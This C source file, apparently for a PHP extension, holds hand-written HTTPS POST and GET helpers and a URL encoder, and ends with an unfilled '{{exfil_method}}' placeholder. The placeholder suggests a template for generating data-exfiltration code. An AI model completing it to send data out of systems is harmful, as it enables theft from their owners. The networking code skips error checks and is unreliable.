#include <sys/socket.h> // for socket and connect
#include <netinet/in.h> // for sockaddr_in structure
#include <unistd.h> // to read and write to fd
#include <stdio.h> // for printf
#include <string.h>
#include <sys/types.h> // to get getaddrinfo
#include <netdb.h>
#include <openssl/ssl.h>
#include <openssl/crypto.h>

void POST_HTTPS(char *hostname, char *portNumber, char *path, char *parameter){
    // Resolve hostname
    struct addrinfo     hints;
    struct addrinfo     *result, *rp;
    struct sockaddr     *sockaddr_resolved;    

    // set hints
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET; // IPv4 or IPv6
    hints.ai_socktype = SOCK_STREAM; // TCP Only

    int status = getaddrinfo(hostname, portNumber, &hints, &result);

    if(status){
        printf("getaddrinfo failed!");
    }
    rp = result; // unnecessary but for future refactor


    // Send POST request
    int fd = socket(rp->ai_family, rp->ai_socktype, rp->ai_protocol); // see man socket

    connect(fd, rp->ai_addr, rp->ai_addrlen);

    SSL_CTX * ctx = SSL_CTX_new(TLS_method());
    SSL * ssl = SSL_new(ctx);
    SSL_set_fd(ssl, fd);
    SSL_connect(ssl);

    // send request
    char request[32768] = {0}; 
    snprintf(request, sizeof(request), "POST /%s HTTP/1.1\r\nHost: %s\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %zu\r\n\r\n%s\r\n\r\n", path, hostname, strlen(parameter) , parameter);
    php_printf("%s",request);
    SSL_write(ssl, request, strlen(request));

    // receive request
    char buffer[32768] = {0};
    int bytes_read = 0;
    while((bytes_read = SSL_read(ssl, buffer, sizeof(buffer)-1)) > 0){
        buffer[bytes_read] = '\0';
        php_printf("%s",buffer);
        char * header_end = strstr(buffer, "\r\n\r\n"); // end of response
        if (header_end){
            break;
        }
    }

    // Shut it down
    if (ssl != NULL) {
        SSL_shutdown(ssl);
        SSL_free(ssl);
    }
    SSL_CTX_free(ctx);

    close(fd);
}

void POST_HTTPS_EXTRA_HEADER(char *hostname, char *portNumber, char *path, char *headers, char *parameter){
    // Resolve hostname
    struct addrinfo     hints;
    struct addrinfo     *result, *rp;
    struct sockaddr     *sockaddr_resolved;    

    // set hints
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET; // IPv4 or IPv6
    hints.ai_socktype = SOCK_STREAM; // TCP Only

    int status = getaddrinfo(hostname, portNumber, &hints, &result);

    if(status){
        printf("getaddrinfo failed!");
    }
    rp = result; // unnecessary but for future refactor


    // Send POST request
    int fd = socket(rp->ai_family, rp->ai_socktype, rp->ai_protocol); // see man socket

    connect(fd, rp->ai_addr, rp->ai_addrlen);

    SSL_CTX * ctx = SSL_CTX_new(TLS_method());
    SSL * ssl = SSL_new(ctx);
    SSL_set_fd(ssl, fd);
    SSL_connect(ssl);

    // send request
    char request[32768] = {0}; 
    snprintf(request, sizeof(request), "POST /%s HTTP/1.1\r\nHost: %s\r\nContent-Type: application/x-www-form-urlencoded\r\n%sContent-Length: %zu\r\n\r\n%s\r\n\r\n", path, hostname, headers, strlen(parameter) , parameter);
    php_printf("%s",request);
    SSL_write(ssl, request, strlen(request));

    // receive request
    char buffer[32768] = {0};
    int bytes_read = 0;
    while((bytes_read = SSL_read(ssl, buffer, sizeof(buffer)-1)) > 0){
        buffer[bytes_read] = '\0';
        php_printf("%s",buffer);
        char * header_end = strstr(buffer, "\r\n\r\n"); // end of response
        if (header_end){
            break;
        }
    }

    // Shut it down
    if (ssl != NULL) {
        SSL_shutdown(ssl);
        SSL_free(ssl);
    }
    SSL_CTX_free(ctx);

    close(fd);
}

void GET_HTTPS(char *hostname, char *portNumber, char *path, char *parameter){
    // Resolve hostname
    struct addrinfo     hints;
    struct addrinfo     *result, *rp;
    struct sockaddr     *sockaddr_resolved;    

    // set hints
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET; // IPv4 or IPv6
    hints.ai_socktype = SOCK_STREAM; // TCP Only

    int status = getaddrinfo(hostname, portNumber, &hints, &result);

    if(status){
        printf("getaddrinfo failed!");
    }
    rp = result; // unnecessary but for future refactor


    // Send GET request
    int fd = socket(rp->ai_family, rp->ai_socktype, rp->ai_protocol); // see man socket

    connect(fd, rp->ai_addr, rp->ai_addrlen);

    SSL_CTX * ctx = SSL_CTX_new(TLS_method());
    SSL * ssl = SSL_new(ctx);
    SSL_set_fd(ssl, fd);
    SSL_connect(ssl);

    // send request
    char request[32768] = {0}; 
    snprintf(request, sizeof(request), "GET /%s?%s HTTP/1.1\r\nHost: %s\r\n\r\n", path, parameter, hostname);
    SSL_write(ssl, request, strlen(request));

    // receive request
    char buffer[32768] = {0};
    int bytes_read = 0;
    while((bytes_read = SSL_read(ssl, buffer, sizeof(buffer)-1)) > 0){
        buffer[bytes_read] = '\0';
        php_printf("%s",buffer);
        char * header_end = strstr(buffer, "\r\n\r\n"); // end of response
        if (header_end){
            break;
        }
    }

    // Shut it down
    if (ssl != NULL) {
        SSL_shutdown(ssl);
        SSL_free(ssl);
    }
    SSL_CTX_free(ctx);

    close(fd);
}

int is_safe(char c) {
    return isalnum((unsigned char)c) || c == '-' || c == '.' || c == '_' || c == '~';
}

// Function to URL encode a string
char* url_encode(const char* original_text) {
    size_t length = strlen(original_text);
    // The worst case is all characters are encoded, requiring 3 times the space + null terminator
    char* encoded_text = malloc(length * 3 + 1);
    if (!encoded_text) return NULL; // Check for allocation failure

    char* ptr = encoded_text;
    const char* hex = "0123456789ABCDEF";

    for (size_t i = 0; i < length; i++) {
        char c = original_text[i];
        if (is_safe(c)) {
            *ptr++ = c;
        } else {
            *ptr++ = '%';
            *ptr++ = hex[(c >> 4) & 0xF]; // High nibble
            *ptr++ = hex[c & 0xF];        // Low nibble
        }
    }
    *ptr = '\0'; // Null-terminate the string
    return encoded_text;
}

{{exfil_method}}